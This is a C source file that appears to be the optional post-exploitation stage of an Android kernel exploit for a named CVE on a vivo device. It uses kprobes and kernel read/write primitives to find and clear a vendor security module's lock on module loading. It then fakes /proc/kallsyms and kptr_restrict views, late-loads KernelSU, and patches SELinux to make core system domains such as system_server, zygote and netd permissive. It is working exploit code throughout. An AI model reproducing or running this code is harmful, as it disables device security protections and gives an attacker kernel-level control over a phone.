/*
 * Optional KernelSU late-load stage for CVE-2026-143204.
 *
 * This is deliberately separate from the credential-escalation chain: the
 * caller already has uid/euid 0, full capabilities and SELinux permissive.
 * If the optional stage fails, the caller still falls back to the root shell.
 *
 * Target-specific facts (all verified against the 6.12.81 g84df9a image and
 * the working 99235/99490 PD2505 notes):
 *   - hooks_defend is a permanent vendor module that guards module loading.
 *   - The effective gate for this kernel is the one-shot
 *     /sys/kernel/bsp_security/unlocked lock:
 *         hooks_defend .data + 0xb28 + 0x20
 *     Clearing it and writing "1" through sysfs unlocks module loading.
 *   - Do NOT clear module_notify_list+0x40 on this kernel: 99235 notes show
 *     it causes an immediate panic.  PHLE/NHLE writes are intentionally not
 *     performed here.
 *   - __tracepoint_sys_exit.funcs is a 64-bit hot pointer.  It must NOT be
 *     zeroed with two 32-bit subtracts (the intermediate pointer is wild and
 *     every syscall exit panics).  The AwesomeHyper 6.12.58 successful
 *     FinaSU late-load run left this pointer untouched and saw no watchdog
 *     effect from shell-origin root; this implementation follows that route.
 *   - manager discovery, ksud path selection, private /proc/kallsyms view and
 *     ksud late-load follow the working CVE-2026-99490 PD2505 implementation.
 */
#ifndef UAR_LATELOAD_INC
#define UAR_LATELOAD_INC

#include <dirent.h>

#define LATE_DEFAULT_KSYMS_RAW  "/data/local/tmp/ksyms_raw.txt"
#define LATE_DEFAULT_KSYMS_ALT  "/data/local/tmp/ksyms.txt"
#define LATE_DEFAULT_WORKDIR    "/data/local/tmp"
#define LATE_ARM64_SYS_UNSHARE 97L
#define LATE_ARM64_SYS_MOUNT   40L
#define LATE_MS_BIND_          0x1000UL
#define LATE_MS_PRIVATE_REC_   (0x4000UL | 0x40000UL)

/* hooks_defend / kernel module layout constants for this target. */
#define LATE_HOOKS_MODNAME          "hooks_defend"
#define LATE_HOOKS_KOBJ_TO_DATA     0x1068ULL
#define LATE_HOOKS_UNLOCKED_LOCK_OFF 0xb48ULL  /* .data+0xb28 attr, +0x20 lock */
#define LATE_MODULE_MEM_DATA_OFF    0x208ULL   /* struct module.mem[1].base */

static char g_late_mgr[128];
static char g_late_ksud[768];
static char g_late_ksyms_raw[512];
static char g_late_ksyms_alt[512];
static char g_late_ksyms_live[512];
static char g_late_kptr_dummy[512];
static char g_late_policy_script[512];
static int g_late_paths_ready;

static void late_init_paths(void)
{
    const char *raw, *alt, *workdir;

    if (g_late_paths_ready)
        return;
    raw = getenv("UAR_KSYMS_RAW");
    alt = getenv("UAR_KSYMS_ALT");
    workdir = getenv("UAR_TMPDIR");
    if (!raw || !*raw)
        raw = LATE_DEFAULT_KSYMS_RAW;
    if (!alt || !*alt)
        alt = LATE_DEFAULT_KSYMS_ALT;
    if (!workdir || !*workdir)
        workdir = LATE_DEFAULT_WORKDIR;
    snprintf(g_late_ksyms_raw, sizeof(g_late_ksyms_raw), "%s", raw);
    snprintf(g_late_ksyms_alt, sizeof(g_late_ksyms_alt), "%s", alt);
    snprintf(g_late_ksyms_live, sizeof(g_late_ksyms_live),
             "%s/ksyms_live.txt", workdir);
    snprintf(g_late_kptr_dummy, sizeof(g_late_kptr_dummy),
             "%s/kptr_dummy", workdir);
    snprintf(g_late_policy_script, sizeof(g_late_policy_script),
             "%s/uar143204_policy.sh", workdir);
    g_late_paths_ready = 1;
}

static int late_valid_pkg(const char *s)
{
    if (!s || !*s || strlen(s) >= 120)
        return 0;
    for (; *s; s++) {
        if (!((*s >= 'a' && *s <= 'z') || (*s >= 'A' && *s <= 'Z') ||
              (*s >= '0' && *s <= '9') || *s == '.' || *s == '_'))
            return 0;
    }
    return 1;
}

static int late_shell_first_line(const char *cmd, char *out, size_t cap)
{
    FILE *pp = popen(cmd, "r");
    char line[512];

    if (!pp)
        return -1;
    if (!fgets(line, sizeof(line), pp)) {
        pclose(pp);
        return -1;
    }
    pclose(pp);
    while (*line == ' ' || *line == '\t')
        memmove(line, line + 1, strlen(line));
    {
        size_t n = strlen(line);
        while (n && (line[n - 1] == '\n' || line[n - 1] == '\r' ||
                     line[n - 1] == ' ' || line[n - 1] == '\t'))
            line[--n] = 0;
    }
    if (!line[0] || strlen(line) + 1 > cap)
        return -1;
    strcpy(out, line);
    return 0;
}

static int late_ksud_lib_has_uapi(const char *path)
{
    FILE *f = fopen(path, "rb");
    long size;
    char *buf;
    int found = 0;

    if (!f)
        return 0;
    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        return 0;
    }
    size = ftell(f);
    if (size < (1L << 20) || size > (128L << 20)) {
        fclose(f);
        return 0;
    }
    rewind(f);
    buf = malloc((size_t)size);
    if (buf && fread(buf, 1, (size_t)size, f) == (size_t)size)
        found = memmem(buf, (size_t)size, "uapi", 4) != NULL;
    free(buf);
    fclose(f);
    return found;
}

/*
 * Discover a KSU-family manager and its in-place ksud library while we still
 * have the launch identity.  The list and the "uapi" fingerprint match the
 * working 99490 PD2505 implementation.
 */
static int resolve_manager(void)
{
    static const char *const managers[] = {
        "com.sukisu.nova",
        "com.sukisu.ultra",
        "com.rifsxd.ksunext",
        "me.weishu.kernelsu",
        "com.resukisu.resukisu",
        "me.yuki.fina",
        "org.rouyashiki.yukisu",
    };
    const char *env = getenv("UAR_MANAGER");
    char chosen[128] = {0};
    char cmd[512], line[512], apk[448], libdir[512];
    unsigned int i;

    {
        const char *ks = getenv("UAR_KSKUD_PATH");

        if (ks && *ks) {
            const char *mgr = getenv("UAR_MANAGER");

            if (!late_valid_pkg(mgr))
                mgr = "me.yuki.fina";
            if (access(ks, X_OK) == 0) {
                snprintf(g_late_mgr, sizeof(g_late_mgr), "%s", mgr);
                snprintf(g_late_ksud, sizeof(g_late_ksud), "%s", ks);
                sb_log("[*] late manager=%s ksud=%s (env)\n",
                       g_late_mgr, g_late_ksud);
                return 0;
            }
            sb_log("[*] UAR_KSKUD_PATH not executable: %s\n", ks);
        }
    }

    if (env && *env) {
        if (!late_valid_pkg(env)) {
            sb_log("[*] UAR_MANAGER has invalid package name\n");
        } else {
            snprintf(cmd, sizeof(cmd), "pm path %s 2>/dev/null | head -1", env);
            if (late_shell_first_line(cmd, line, sizeof(line)) == 0 &&
                !strncmp(line, "package:", 8))
                snprintf(chosen, sizeof(chosen), "%s", env);
        }
    }
    if (!chosen[0]) {
        for (i = 0; i < sizeof(managers) / sizeof(managers[0]); i++) {
            snprintf(cmd, sizeof(cmd), "pm path %s 2>/dev/null | head -1",
                     managers[i]);
            if (late_shell_first_line(cmd, line, sizeof(line)) == 0 &&
                !strncmp(line, "package:", 8)) {
                snprintf(chosen, sizeof(chosen), "%s", managers[i]);
                break;
            }
        }
    }
    if (!chosen[0]) {
        sb_log("[*] no installed KSU-family manager found\n");
        return -1;
    }
    snprintf(g_late_mgr, sizeof(g_late_mgr), "%s", chosen);
    snprintf(cmd, sizeof(cmd),
             "pm path %s 2>/dev/null | head -1 | cut -d: -f2", chosen);
    if (late_shell_first_line(cmd, apk, sizeof(apk)) != 0) {
        sb_log("[*] manager %s has no APK path\n", chosen);
        return -1;
    }
    {
        char *slash = strrchr(apk, '/');

        if (!slash)
            return -1;
        *slash = 0;
        snprintf(libdir, sizeof(libdir), "%s/lib/arm64", apk);
    }
    g_late_ksud[0] = 0;
    {
        DIR *dir = opendir(libdir);
        struct dirent *de;

        if (dir) {
            while ((de = readdir(dir)) != NULL) {
                char path[600];
                size_t nl = strlen(de->d_name);

                if (nl < 4 || strcmp(de->d_name + nl - 3, ".so"))
                    continue;
                snprintf(path, sizeof(path), "%s/%s", libdir, de->d_name);
                if (late_ksud_lib_has_uapi(path)) {
                    snprintf(g_late_ksud, sizeof(g_late_ksud), "%s", path);
                    break;
                }
            }
            closedir(dir);
        }
    }
    if (!g_late_ksud[0]) {
        char fallback[600];

        snprintf(fallback, sizeof(fallback), "%s/libksud.so", libdir);
        if (late_ksud_lib_has_uapi(fallback))
            snprintf(g_late_ksud, sizeof(g_late_ksud), "%s", fallback);
    }
    if (!g_late_ksud[0]) {
        sb_log("[*] manager %s: no ksud library with uapi marker in %s\n",
               chosen, libdir);
        return -1;
    }
    sb_log("[*] late manager=%s ksud=%s\n", g_late_mgr, g_late_ksud);
    return 0;
}

static int late_module_live(void)
{
    FILE *f = fopen("/proc/modules", "r");
    char line[512];
    int live = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "kernelsu ", 9) && strstr(line, " Live")) {
            live = 1;
            break;
        }
    }
    fclose(f);
    return live;
}

static char g_late_su[256];

static int late_find_su(void)
{
    static const char *const candidates[] = {
        "su", "/system/bin/su", "/data/adb/ksu/bin/su"
    };
    char cmd[384], out[384];
    unsigned int i;

    for (i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        snprintf(cmd, sizeof(cmd), "%s -c id 2>/dev/null", candidates[i]);
        if (late_shell_first_line(cmd, out, sizeof(out)) == 0 &&
            strstr(out, "uid=0")) {
            snprintf(g_late_su, sizeof(g_late_su), "%s", candidates[i]);
            return 0;
        }
    }
    g_late_su[0] = 0;
    return -1;
}

static int late_run_pid_timeout(pid_t pid, int timeout_ms)
{
    int st = 0, t, loops = timeout_ms / 100;

    for (t = 0; t < loops; t++) {
        pid_t w = waitpid(pid, &st, WNOHANG);

        if (w == pid)
            return WIFEXITED(st) ? WEXITSTATUS(st) : -2;
        if (w < 0)
            return -3;
        usleep(100000);
    }
    (void)kill(pid, SIGKILL);
    (void)waitpid(pid, &st, 0);
    return 124;
}

static int late_run_su_cmd(const char *cmd)
{
    pid_t pid;

    if (!g_late_su[0] && late_find_su() != 0)
        return -1;
    pid = fork();
    if (pid < 0)
        return -1;
    if (pid == 0) {
        execlp(g_late_su, g_late_su, "-c", cmd, (char *)NULL);
        _exit(127);
    }
    return late_run_pid_timeout(pid, 15000);
}

static int late_load_prereqs(void)
{
    late_init_paths();
    if (!g_late_ksud[0])
        return 0;
    return access(g_late_ksyms_raw, R_OK) == 0 ||
           access(g_late_ksyms_alt, R_OK) == 0;
}

/* Convert our 3-column ksyms.txt (addr type name) or upstream 2-column
 * ksyms (addr name) into a live /proc/kallsyms-format file for this boot. */
static int late_build_live_kallsyms(uint64_t slide)
{
    const char *raw;
    FILE *in;
    FILE *out;
    char line[512];
    unsigned long long added = 0;

    late_init_paths();
    raw = access(g_late_ksyms_raw, R_OK) == 0 ?
          g_late_ksyms_raw : g_late_ksyms_alt;
    in = fopen(raw, "r");
    if (!in) {
        sb_log("[*] late ksyms raw missing (%s / %s)\n",
               g_late_ksyms_raw, g_late_ksyms_alt);
        return -1;
    }
    out = fopen(g_late_ksyms_live, "w");
    if (!out) {
        fclose(in);
        sb_log("[*] late ksyms live open failed errno=%d\n", errno);
        return -1;
    }
    while (fgets(line, sizeof(line), in)) {
        char *p = line, *end, *name;
        unsigned long long addr;
        size_t n;
        char type = 'T';

        while (*p == ' ' || *p == '\t')
            p++;
        addr = strtoull(p, &end, 16);
        if (end == p)
            continue;
        p = end;
        while (*p == ' ' || *p == '\t')
            p++;
        /* Optional one-letter symbol type followed by whitespace. */
        if (((*p >= 'A' && *p <= 'Z') || (*p >= 'a' && *p <= 'z')) &&
            (p[1] == ' ' || p[1] == '\t')) {
            type = *p;
            p += 2;
            while (*p == ' ' || *p == '\t')
                p++;
        }
        name = p;
        n = strlen(name);
        while (n && (name[n - 1] == '\n' || name[n - 1] == '\r' ||
                     name[n - 1] == ' ' || name[n - 1] == '\t'))
            name[--n] = 0;
        if (!*name)
            continue;
        fprintf(out, "%016llx %c %s\n", addr + slide, type, name);
        added++;
    }
    fflush(out);
    fsync(fileno(out));
    fclose(out);
    fclose(in);
    chmod(g_late_ksyms_live, 0644);
    sb_log("[*] late ksyms live written n=%llu raw=%s\n", added, raw);
    return added > 100000ULL ? 0 : -1;
}

static int late_setup_view_ns(void)
{
    long rc;
    int fd;

    late_init_paths();
    rc = syscall(LATE_ARM64_SYS_UNSHARE, 0x20000L); /* CLONE_NEWNS */
    if (rc != 0) {
        sb_log("[*] late unshare failed rc=%ld errno=%d\n", rc, errno);
        return -1;
    }
    rc = syscall(LATE_ARM64_SYS_MOUNT, 0L, (long)"/", 0L,
                 (long)LATE_MS_PRIVATE_REC_, 0L);
    if (rc != 0) {
        sb_log("[*] late mount private failed rc=%ld errno=%d\n", rc, errno);
        return -1;
    }
    rc = syscall(LATE_ARM64_SYS_MOUNT, (long)g_late_ksyms_live,
                 (long)"/proc/kallsyms", 0L, (long)LATE_MS_BIND_, 0L);
    if (rc != 0) {
        sb_log("[*] late bind kallsyms failed rc=%ld errno=%d\n", rc, errno);
        return -1;
    }
    {
        int tfd = open(g_late_kptr_dummy, O_WRONLY | O_CREAT | O_TRUNC,
                       0644);

        if (tfd >= 0) {
            (void)!write(tfd, "2", 1);
            close(tfd);
        }
    }
    rc = syscall(LATE_ARM64_SYS_MOUNT, (long)g_late_kptr_dummy,
                 (long)"/proc/sys/kernel/kptr_restrict", 0L,
                 (long)LATE_MS_BIND_, 0L);
    if (rc != 0) {
        sb_log("[*] late bind kptr dummy failed rc=%ld errno=%d\n", rc, errno);
        return -1;
    }
    fd = open("/proc/kallsyms", O_RDONLY);
    if (fd >= 0) {
        char b[128];
        ssize_t n = read(fd, b, sizeof(b) - 1);

        close(fd);
        if (n > 0) {
            char *nl;

            b[n] = 0;
            nl = strchr(b, '\n');
            if (nl)
                *nl = 0;
            sb_log("[*] late kallsyms probe: %s\n", b);
        }
    } else {
        sb_log("[*] late kallsyms open failed errno=%d\n", errno);
        return -1;
    }
    return 0;
}

/*
 * Fetch hooks_defend's module kobject with a single module_sect_read kprobe.
 * Reading any exposed section file triggers it; .data is tried first because
 * some builds expose it, then __jump_table (which 99235 notes is always
 * exposed on this PD2505 kernel).
 */
static int late_hooks_kobj(uint64_t *kobj_out)
{
    static const char *const sections[] = {
        "/sys/module/hooks_defend/sections/.data",
        "/sys/module/hooks_defend/sections/__jump_table",
        "/sys/module/hooks_defend/sections/.text",
        "/sys/module/hooks_defend/sections/.bss",
    };
    char filt[64];
    uint64_t kobj = 0;
    int attempt;

    tf_write("kprobe_events", "-:kprobes/g99490\n");
    tf_write("kprobe_events", "-:g99490\n");
    if (tf_write("kprobe_events",
                 "p:g99490 module_sect_read kobj=$arg2:x64\n") != 0) {
        sb_log("[*] late gateleak probe write failed errno=%d\n", errno);
        return -1;
    }
    snprintf(filt, sizeof(filt), "common_pid == %d\n", (int)getpid());
    tf_write("events/kprobes/g99490/filter", filt);
    tf_write("events/kprobes/g99490/enable", "1\n");
    tf_trunc("trace");
    tf_write("tracing_on", "1\n");
    for (attempt = 0; attempt < 8 && !kobj; attempt++) {
        char *buf;
        unsigned int i;

        for (i = 0; i < sizeof(sections) / sizeof(sections[0]); i++) {
            int fd = open(sections[i], O_RDONLY);

            if (fd >= 0) {
                char b[64];
                ssize_t n = read(fd, b, sizeof(b));

                (void)n;
                close(fd);
            }
        }
        usleep(12000);
        tf_write("tracing_on", "0\n");
        buf = tf_read_all("trace", NULL);
        if (buf) {
            char *line = buf;

            while ((line = strstr(line, "g99490")) != NULL) {
                char *beg = line;

                while (beg > buf && beg[-1] != '\n')
                    beg--;
                kobj = trace_hex(beg, "kobj=");
                if (kobj)
                    break;
                line = strchr(line, '\n');
                if (!line)
                    break;
                line++;
            }
            free(buf);
        }
        if (!kobj)
            tf_write("tracing_on", "1\n");
    }
    tf_write("tracing_on", "0\n");
    tf_write("events/kprobes/g99490/enable", "0\n");
    tf_write("kprobe_events", "-:g99490\n");
    if (!kobj)
        return -1;
    *kobj_out = kobj;
    return 0;
}

/*
 * Verify that the kobject obtained from module_sect_read belongs to
 * hooks_defend, then read its MOD_DATA base from struct module.mem[1].
 * This avoids trusting a single hard-coded kobject-to-section delta.
 */
static int late_hooks_data_from_kobj(uint64_t kobj, uint64_t *data_out)
{
    uint64_t mod = kobj - 0x68ULL; /* struct module.mkobj.kobj */
    uint64_t addrs[7], vals[7];
    char name[57];
    uint64_t mem;
    unsigned int i;

    for (i = 0; i < 7U; i++)
        addrs[i] = mod + 0x18ULL + 8ULL * i;
    if (kread_addrs(addrs, 7, vals) != 0)
        return -1;
    memcpy(name, vals, 56);
    name[56] = 0;
    if (strcmp(name, LATE_HOOKS_MODNAME) != 0) {
        sb_log("[*] hooks_defend kobj module-name mismatch: %s\n", name);
        return -1;
    }
    mem = mod + LATE_MODULE_MEM_DATA_OFF;
    if (kread_addrs(&mem, 1, &vals[0]) != 0 || vals[0] == 0)
        return -1;
    *data_out = vals[0];
    sb_log("[*] hooks_defend mod=%#" PRIx64 " data=%#" PRIx64
           " (mod-0x1000=%#" PRIx64 ")\n",
           mod, *data_out, mod - 0x1000ULL);
    return 0;
}

/*
 * Fallback for a kernel where the section sysfs trigger is unavailable:
 * walk the global module list with the arbitrary-read kprobe and locate the
 * module named hooks_defend, then read module.mem[MOD_DATA].base.
 * The target's `modules` link symbol is 0x10 bytes before
 * module_notify_list (verified in verify_profile.py).
 */
static int late_hooks_data_from_modules(uint64_t slide, uint64_t *data_out)
{
    uint64_t head = g_prof.sym_module_notify_list + slide - 0x10ULL;
    uint64_t next = 0;
    unsigned int i;

    if (kread_addrs(&head, 1, &next) != 0 || !next)
        return -1;
    for (i = 0; i < 512U; i++) {
        uint64_t mod, addrs[8], vals[8];
        char name[49];
        unsigned int j;

        if (next == head)
            break;
        if ((next >> 48) != 0xffffULL)
            return -1;
        mod = next - 8ULL;
        for (j = 0; j < 8U; j++)
            addrs[j] = mod + 0x08ULL + 8ULL * j;
        if (kread_addrs(addrs, 8, vals) != 0)
            return -1;
        memcpy(name, &vals[2], 48);
        name[48] = 0;
        if (!strcmp(name, LATE_HOOKS_MODNAME)) {
            uint64_t mem = mod + LATE_MODULE_MEM_DATA_OFF;
            uint64_t data = 0;

            if (kread_addrs(&mem, 1, &data) != 0 || !data)
                return -1;
            sb_log("[*] hooks_defend module=%#" PRIx64 " data=%#" PRIx64
                   " (mod-0x1000=%#" PRIx64 ")\n", mod, data,
                   mod - 0x1000ULL);
            *data_out = data;
            return 0;
        }
        next = vals[0];
    }
    return -1;
}

static int late_read_u32(uint64_t addr, uint32_t *value)
{
    uint64_t v = 0;

    if (kread_addrs(&addr, 1, &v) != 0)
        return -1;
    *value = (uint32_t)v;
    return 0;
}

static int late_write_file(const char *path, const char *text)
{
    int fd = open(path, O_WRONLY | O_CLOEXEC);
    size_t len = strlen(text);
    ssize_t n;

    if (fd < 0)
        return -errno;
    n = write(fd, text, len);
    close(fd);
    return n == (ssize_t)len ? 0 : -EIO;
}

static int late_read_small_file(const char *path, char *buf, size_t cap)
{
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    ssize_t n;

    if (fd < 0)
        return -errno;
    n = read(fd, buf, cap - 1);
    close(fd);
    if (n <= 0)
        return -EIO;
    buf[n] = 0;
    return 0;
}

static int late_unlock_hooks_defend(uint64_t data, uint64_t slide,
                                    const struct sock_filter *filter,
                                    const int cpus[RECLAIM_CPU_COUNT])
{
    uint64_t attr = data + 0xb28ULL;
    uint64_t lock_addr = data + LATE_HOOKS_UNLOCKED_LOCK_OFF;
    uint64_t name_ptr = 0, name_addrs[8], name_vals[8];
    char name[65];
    uint32_t lock = 0;
    char rb[16];
    int err;
    unsigned int i;

    if ((data >> 48) != 0xffffULL || (data & 0x7U) != 0) {
        sb_log("[*] late hooks_defend data pointer invalid: %#" PRIx64 "\n",
               data);
        return -1;
    }
    if (kread_addrs(&attr, 1, &name_ptr) != 0 || !name_ptr) {
        sb_log("[*] late unlocked attr name pointer kread failed\n");
        return -1;
    }
    for (i = 0; i < 8U; i++)
        name_addrs[i] = name_ptr + 8ULL * i;
    if (kread_addrs(name_addrs, 8, name_vals) != 0) {
        sb_log("[*] late unlocked attr name kread failed\n");
        return -1;
    }
    memcpy(name, name_vals, 64);
    name[64] = 0;
    if (strcmp(name, "unlocked") != 0) {
        sb_log("[*] hooks_defend unlocked attr mismatch: %s\n", name);
        return -1;
    }
    if (late_read_u32(lock_addr, &lock) != 0) {
        sb_log("[*] late unlocked.lock kread failed\n");
        return -1;
    }
    sb_log("[*] hooks_defend data=%#" PRIx64 " unlocked.lock@%#" PRIx64
           "=%#x\n", data, lock_addr, lock);
    if (lock != 0U &&
        !do_stage_b_write(slide, lock_addr, lock,
                          "hooks_defend.unlocked.lock", filter, cpus)) {
        sb_log("[*] late unlocked.lock write failed\n");
        return -1;
    }
    if (late_read_u32(lock_addr, &lock) != 0 || lock != 0U) {
        sb_log("[*] late unlocked.lock still set after write: %#x\n", lock);
        return -1;
    }
    err = late_write_file("/sys/kernel/bsp_security/unlocked", "1\n");
    if (err != 0) {
        sb_log("[*] late unlocked sysfs write failed err=%d\n", -err);
        return -1;
    }
    if (late_read_small_file("/sys/kernel/bsp_security/unlocked", rb,
                             sizeof(rb)) != 0 || rb[0] != '1') {
        sb_log("[*] late unlocked sysfs verify failed\n");
        return -1;
    }
    sb_log("[+] vivo hooks_defend unlocked\n");
    return 0;
}

static int late_ksu_late_load(void)
{
    int variant;

    if (late_module_live()) {
        sb_log("[*] kernelsu already Live; skip late-load\n");
        return 1;
    }
    for (variant = 0; variant < 2; variant++) {
        pid_t pid = fork();
        int st = 0, done = 0, t;

        if (pid == 0) {
            if (variant == 0)
                execl(g_late_ksud, g_late_ksud, "late-load", "--allow-shell",
                      "--package-name", g_late_mgr, (char *)NULL);
            else
                execl(g_late_ksud, g_late_ksud, "late-load", (char *)NULL);
            _exit(127);
        }
        if (pid < 0) {
            sb_log("[*] late ksud fork failed errno=%d\n", errno);
            return 0;
        }
        sb_log("[*] late ksud v%d start pid=%d pkg=%s\n", variant, (int)pid,
               g_late_mgr);
        for (t = 0; t < 200; t++) {
            pid_t w = waitpid(pid, &st, WNOHANG);

            if (w == pid) {
                done = 1;
                break;
            }
            if (w < 0)
                break;
            if (late_module_live())
                break;
            usleep(100000);
        }
        sb_log("[*] late ksud v%d done=%d rc=%d live=%d\n", variant, done,
               done && WIFEXITED(st) ? WEXITSTATUS(st) : -1,
               late_module_live());
        for (t = 0; t < 30; t++) {
            if (late_module_live())
                return 1;
            usleep(100000);
        }
        if (!done)
            break;
    }
    return late_module_live();
}

static int late_run_ksud_arg(const char *arg)
{
    char cmd[1400];
    pid_t pid;

    if (late_find_su() == 0) {
        snprintf(cmd, sizeof(cmd), "'%s' %s", g_late_ksud, arg);
        return late_run_su_cmd(cmd);
    }
    pid = fork();

    if (pid < 0)
        return -1;
    if (pid == 0) {
        execl(g_late_ksud, g_late_ksud, arg, (char *)NULL);
        _exit(127);
    }
    return late_run_pid_timeout(pid, 15000);
}

/*
 * ksud late-load leaves KSU half-initialised: post-fs-data and services
 * must run before the manager is opened, otherwise the manager deadlocks
 * or restarts (99235 PD2505 notes).  These steps were also used by the
 * working 99235 g84df9a adapter.
 */
static void late_ksu_post_init(void)
{
    static const char *const args[] = {
        "install", "post-fs-data", "services"
    };
    unsigned int i;

    for (i = 0; i < sizeof(args) / sizeof(args[0]); i++) {
        int rc = late_run_ksud_arg(args[i]);

        sb_log("[*] late ksud %s rc=%d\n", args[i], rc);
        usleep(100000);
    }
}

/*
 * Apply the 99490/99235 SELinux allow set after the KSU policy reload.
 * The script is piped through ksud's own debug-su path; do not restore
 * enforcing here because the root-shell fallback still needs the permissive
 * window of this boot.
 */
static void late_apply_policy_patch(void)
{
    FILE *f;
    char cmd[2048];
    int rc;

    late_init_paths();
    f = fopen(g_late_policy_script, "w");
    if (!f) {
        sb_log("[*] late policy script open failed errno=%d\n", errno);
        return;
    }
    {
        static const char *const rules[] = {
            "allow domain unlabeled packet send",
            "allow domain unlabeled packet recv",
            "allow kernel unlabeled packet send",
            "allow kernel unlabeled packet recv",
        };
        static const char *const permissive[] = {
            "hal_audio_default",
            "hal_camera_default",
            "vivocameraserver",
            "hal_sensorfactory_default",
            "vendor_hal_poweroptservice_qti",
            "vendor_shsusrd",
            "zygote",
            "system_server",
            "netd",
            "logd",
            "hal_health_default",
        };
        unsigned int i;

        for (i = 0; i < sizeof(rules) / sizeof(rules[0]); i++)
            fprintf(f, "'%s' sepolicy patch '%s'\n", g_late_ksud, rules[i]);
        for (i = 0; i < sizeof(permissive) / sizeof(permissive[0]); i++)
            fprintf(f, "'%s' sepolicy patch 'permissive %s'\n",
                    g_late_ksud, permissive[i]);
        fprintf(f, "for D in $(dmesg 2>/dev/null | sed -n "
                "'s/.*scontext=u:r:\\([a-z_0-9]*\\):s0.*permissive=0.*/\\1/p' "
                "| sort -u); do case \"$D\" in kernel|shell|init|ueventd) "
                "continue;; esac; '%s' sepolicy patch \"permissive $D\"; "
                "done\ntrue\n", g_late_ksud);
    }
    fflush(f);
    fsync(fileno(f));
    fclose(f);
    chmod(g_late_policy_script, 0644);

    snprintf(cmd, sizeof(cmd), "'%s' debug su < '%s' 2>&1",
             g_late_ksud, g_late_policy_script);
    {
        FILE *pp = popen(cmd, "r");
        char line[512];

        if (!pp) {
            sb_log("[*] late policy patch popen failed errno=%d\n", errno);
            return;
        }
        while (fgets(line, sizeof(line), pp)) {
            size_t n = strlen(line);

            while (n && (line[n - 1] == '\n' || line[n - 1] == '\r'))
                line[--n] = 0;
            if (*line)
                sb_log("  policy| %s\n", line);
        }
        rc = pclose(pp);
        sb_log("[*] late policy patch rc=%d\n", rc);
    }
}

static void late_maybe_restore_enforcing(void)
{
    const char *want = getenv("UAR_RESTORE_ENFORCING");
    char rb[16];
    int err;

    if (!want || strcmp(want, "1") != 0)
        return;
    if (late_find_su() == 0) {
        int rc = late_run_su_cmd("echo 1 > /sys/fs/selinux/enforce");

        usleep(100000);
        if (late_find_su() == 0) {
            sb_log("[*] enforcing restored via su rc=%d\n", rc);
        } else {
            (void)late_run_su_cmd("echo 0 > /sys/fs/selinux/enforce");
            sb_log("[*] enforcing broke su; reverted to permissive\n");
        }
        return;
    }
    err = late_write_file("/sys/fs/selinux/enforce", "1\n");
    if (err != 0) {
        sb_log("[*] restore enforcing failed err=%d\n", -err);
        return;
    }
    if (late_read_small_file("/sys/fs/selinux/enforce", rb,
                             sizeof(rb)) == 0)
        sb_log("[*] enforcing restored value=%c\n", rb[0]);
}

/*
 * Complete optional late-load flow.  Returns 0 only when kernelsu is Live.
 * It never halts the caller: a failed attempt falls back to the root shell.
 */
static int late_load_attempt(uint64_t slide, const struct sock_filter *filter,
                             const int cpus[RECLAIM_CPU_COUNT])
{
    uint64_t kobj = 0, data = 0;
    int live;

    if (!g_late_ksud[0]) {
        sb_log("[*] late-load: retrying manager resolution after root\n");
        (void)resolve_manager();
    }
    if (!g_late_ksud[0]) {
        sb_log("[*] late-load skipped: no manager/ksud\n");
        return -1;
    }
    if (!late_load_prereqs()) {
        sb_log("[*] late-load skipped: ksyms_raw.txt missing\n");
        return -1;
    }
    if (late_module_live()) {
        sb_log("[*] late-load skipped: kernelsu already Live\n");
        return 0;
    }
    if (access("/sys/module/hooks_defend", F_OK) == 0) {
        if (late_hooks_kobj(&kobj) == 0 && kobj != 0 &&
            late_hooks_data_from_kobj(kobj, &data) == 0) {
            sb_log("[*] hooks_defend kobj=%#" PRIx64 " data=%#" PRIx64 "\n",
                   kobj, data);
        } else if (late_hooks_data_from_modules(slide, &data) == 0) {
            sb_log("[*] hooks_defend data from modules list=%#" PRIx64 "\n",
                   data);
        } else {
            sb_log("[*] late-load aborted: hooks_defend data not found\n");
            return -1;
        }
        if (late_unlock_hooks_defend(data, slide, filter, cpus) != 0)
            return -1;
    } else {
        sb_log("[*] hooks_defend absent; module gate unlock skipped\n");
    }
    if (late_build_live_kallsyms(slide) != 0)
        return -1;
    if (late_setup_view_ns() != 0)
        return -1;
    live = late_ksu_late_load();
    if (!live) {
        sb_log("[*] late-load failed: kernelsu not Live\n");
        return -1;
    }
    /* The upstream AwesomeHyper successful FinaSU run stopped at
     * "kernelsu Live" and never touched __tracepoint_sys_exit.funcs.
     * Post-init/policy work is optional until this minimal hand-off is
     * validated on the target. */
    {
        const char *post = getenv("UAR_LATE_POST_INIT");

        if (post && strcmp(post, "0") != 0) {
            usleep(200000);
            late_ksu_post_init();
            usleep(100000);
            late_apply_policy_patch();
            usleep(100000);
            late_maybe_restore_enforcing();
        }
    }
    sb_log("[+] late-load done: kernelsu Live manager=%s\n", g_late_mgr);
    return 0;
}

#endif /* UAR_LATELOAD_INC */
